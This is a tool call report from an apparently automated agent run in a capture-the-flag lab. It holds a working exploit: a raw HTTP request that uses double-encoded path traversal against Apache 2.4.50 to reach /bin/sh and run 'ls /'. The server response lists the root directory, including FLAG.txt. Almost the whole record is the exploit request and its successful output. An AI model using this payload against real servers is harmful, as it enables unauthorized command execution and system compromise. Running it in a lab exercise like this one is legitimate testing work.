# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: rce_ls_root_dir
- **Call ID**: 3KZ49l9POQ1o4F5OLJkKr4zGduq

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
packet: |-
    POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh HTTP/1.1
    Host: 127.0.0.1:32809
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)

    echo;ls /;echo
redirect-times: 0
show-request: "no"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32809/cgi-bin/.%25%2532%2565/.%25%2532%2565/.%25%2532%2565/.%25%2532%2565/bin/sh (https=false)
[info] request packet (230 bytes):
POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh HTTP/1.1
Host: 127.0.0.1:32809
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Content-Length: 14

echo;ls /;echo
[info] remote 127.0.0.1:32809 is open
[info] dns: 83ns, connect: 377.714µs, server: 5.504973ms, total: 13.313305ms
[info] response: HTTP/1.1 200 OK (body size: 111)
[info] response packet [size:201] saved to /home/djx/yakit-projects/temp/http-response-20675429.txt
[info] response packet (201 bytes):
HTTP/1.1 200 OK
Date: Tue, 08 Dec 2026 20:46:46 GMT
Server: Apache/2.4.50 (Unix)
Content-Length: 95

FLAG.txt
bin
boot
dev
etc
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var


``````````

## STDERR

(empty)
